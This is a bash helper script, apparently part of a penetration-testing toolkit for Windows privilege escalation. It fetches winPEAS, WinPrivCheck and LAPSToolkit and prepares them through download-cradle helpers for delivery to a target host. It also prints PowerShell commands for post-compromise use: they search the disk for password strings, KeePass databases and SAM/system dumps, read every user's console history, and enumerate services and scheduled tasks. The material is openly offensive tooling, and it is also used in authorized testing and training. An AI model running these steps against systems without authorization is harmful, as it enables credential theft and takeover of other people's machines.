#!/bin/bash

download_winPEAS () {
    local url="https://github.com/peass-ng/PEASS-ng/releases"
    if [[ -z $winpeas_arch ]]; then
        winpeas_arch="x64"
        echo "No winPEAS architecture specified. Defaulting to x64."
    fi
    if [ -f "winPEAS${winpeas_arch}.exe" ]; then
        echo "winPEAS${winpeas_arch}.exe already exists."
    else
        local release_tag=$(curl -s $url | grep "releases/tag" | head -n 1 | grep -oP 'tag/\K[^"]+' )
        echo "Latest release tag: $release_tag"
        local release_url="https://github.com/peass-ng/PEASS-ng/releases/expanded_assets/${release_tag}"
        echo "Release URL: $release_url"
        local winpeas_link="$(curl -s $release_url | grep winPEAS${winpeas_arch}.exe | grep -oP 'href="\K[^"]+')"
        echo "winPEAS link: $winpeas_link"
        wget "https://github.com$winpeas_link" -O winPEAS${winpeas_arch}.exe
    fi
    generate_windows_download "winPEAS${winpeas_arch}.exe"
}

download_winpeas_ps1() {
    local url="https://raw.githubusercontent.com/peass-ng/PEASS-ng/refs/heads/master/winPEAS/winPEASps1/winPEAS.ps1"
    if [ -f winPEAS.ps1 ]; then
        echo "winPEAS.ps1 already exists."
    else
        wget "$url" -O winPEAS.ps1
    fi
    generate_iwr_cradle "winPEAS.ps1"
}

download_winpeas_bat() {

    local url="https://raw.githubusercontent.com/peass-ng/PEASS-ng/refs/heads/master/winPEAS/winPEASbat/winPEAS.bat"
    if [ -f winPEAS.bat ]; then
        echo "winPEAS.bat already exists."
    else
        wget "$url" -O winPEAS.bat
    fi
    generate_windows_download "winPEAS.bat"
}

download_winpeas () {
    download_winPEAS
}

download_winprivcheck() {
    local url="https://raw.githubusercontent.com/codingo/OSCP-2/refs/heads/master/Windows/WinPrivCheck.bat"
    if [ -f WinPrivCheck.bat ]; then
        echo "WinPrivCheck.bat already exists."
    else
        wget "$url" -O WinPrivCheck.bat
    fi
    generate_windows_download "WinPrivCheck.bat"
}

get_powershell_search_commands() {
    echo 'Get-ChildItem -Path C:\ -Recurse -Force -ErrorAction SilentlyContinue -Include "*.txt","*.log","*.xml","*.ini" | Where-Object { $_.FullName -notmatch "microsoft|windows" } | ForEach-Object { "$($_.Directory.FullName)\$($_.Name)"}'
    echo 'Get-ChildItem -Path C:\Users -Recurse -Force -ErrorAction SilentlyContinue -Include "*.txt","*.log","*.xml","*.ini" | ForEach-Object { "$($_.Directory.FullName)\$($_.Name)"}'
    echo 'Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Directory.FullName)\$($_.Name)"}'
    echo 'Get-ChildItem -Path C:\ -Recurse -Force -ErrorAction SilentlyContinue -Include "*.kdbx" | Where-Object { $_.FullName -notmatch "microsoft|windows" } | ForEach-Object { "$($_.Directory.FullName)\$($_.Name)"}'
    echo 'Get-ChildItem -Path C:\ -Recurse -Force -ErrorAction SilentlyContinue -Include "*.txt","*.log","*.xml","*.ini" | Where-Object { $_.FullName -notmatch "microsoft|windows" } | Select-String -Pattern "password"'
    echo 'Find possibly sam/system dumps'
    echo 'Get-ChildItem -Recurse -ErrorAction SilentlyContinue | Select-String -Pattern "^reg"'    
    get_powershell_services_command
    get_powershell_scheduled_tasks_command
    get_psconsole_history
    check_writable_services

}

get_powershell_services_command(){
    echo 'Get-Service'
    echo 'Get-WmiObject win32_service | Select-Object Name, PathName'
    echo 'Get-WmiObject Win32_Service | Select-Object Name, DisplayName, StartName, State | Format-Table -AutoSize'
}

get_command_search_commands() {
    echo 'cd c:\;'
    echo 'dir /s /b | findstr "txt$ log$ ini$ conf$ properties$ xml$" | findstr /v "windows microsoft"'
}

get_powershell_scheduled_tasks_command() {

    echo 'Get-ScheduledTask | ForEach-Object {'
    echo '    $taskName = $_.TaskName'
    echo '    $taskPath = $_.TaskPath'
    echo '    $taskActions = $_.Actions'
    echo '    $logonUser = $_.Principal.UserId'
    echo '    $triggers = $_.Triggers'
    echo '    Write-Host "Task Name: $taskName"'
    echo '    Write-Host "Task Path: $taskPath"'
    echo '    Write-Host "Logon User: $logonUser"'
    echo '    Foreach ($trigger in $triggers) {'
    echo '        Write-Host " Details of Trigger: $trigger"'
    echo '        if ($trigger.Repetition.Interval) { '
    echo '          $Repeats = $trigger.Repetition.Interval'
    echo '          Write-Host "  Trigger repeats: $Repeats"'
    echo '        }'
    echo '        if ($trigger.StartBoundary) {'
    echo '          $StartTime = $trigger.StartBoundary'
    echo '          Write-Host "  Trigger starts at: $StartTime"'
    echo '        }'
    echo '    }'
    echo '    if ($taskActions) {'
    echo '        foreach ($action in $taskActions) {'
    echo '            Write-Host "  Action Type: $($action.ActionType)"'
    echo '            Write-Host "  Executable: $($action.Execute)"'
    echo '            Write-Host "  Arguments: $($action.Arguments)"'
    echo '            Write-Host "  Working Directory: $($action.WorkingDirectory)"'
    echo '        }'
    echo '    } else {'
    echo '        Write-Host "  No actions defined for this task."'
    echo '    }'
    echo '    Write-Host "" # Add a blank line for readability'
    echo '}'
}

get_service_details_command() {
    if [[ -z "$1" ]]; then
        echo "Service name is required."
        return 1
    fi
    echo "Get-WmiObject win32_service -Filter \"Name='$1'\" | Select-Object *"
}

get_psconsole_history() {

    echo 'Get-ChildItem -Path C:\Users -Recurse -Force -ErrorAction SilentlyContinue -Include "ConsoleHost_history.txt" | ForEach-Object { Get-Content $_.FullName }'

}

get_log_powershell_script() {
    local $session_file="Session_$ip.txt"
    if [[ -z $session_file_folder ]]; then
        session_file_folder="C:\\Temp\\"
    fi
    echo "Start-Transcript -Path $session_file -Append"
    echo "Stop-Transcript"
    upload_file "$session_file" "$session_file_folder$session_file"

}

download_laps_toolkit() {
    local url="https://raw.githubusercontent.com/leoloobeek/LAPSToolkit/refs/heads/master/LAPSToolkit.ps1"
    if [ ! -f "LAPSToolkit.ps1" ]; then
        wget "$url" -O "LAPSToolkit.ps1"
    fi
    generate_windows_download "LAPSToolkit.ps1"
    echo ". .\\LAPSToolkit.ps1"
}

check_writable_services() {
    cp $SCRIPTDIR/../ps1/check_writable_services.ps1 .
    generate_iwr_cradle "check_writable_services.ps1"
}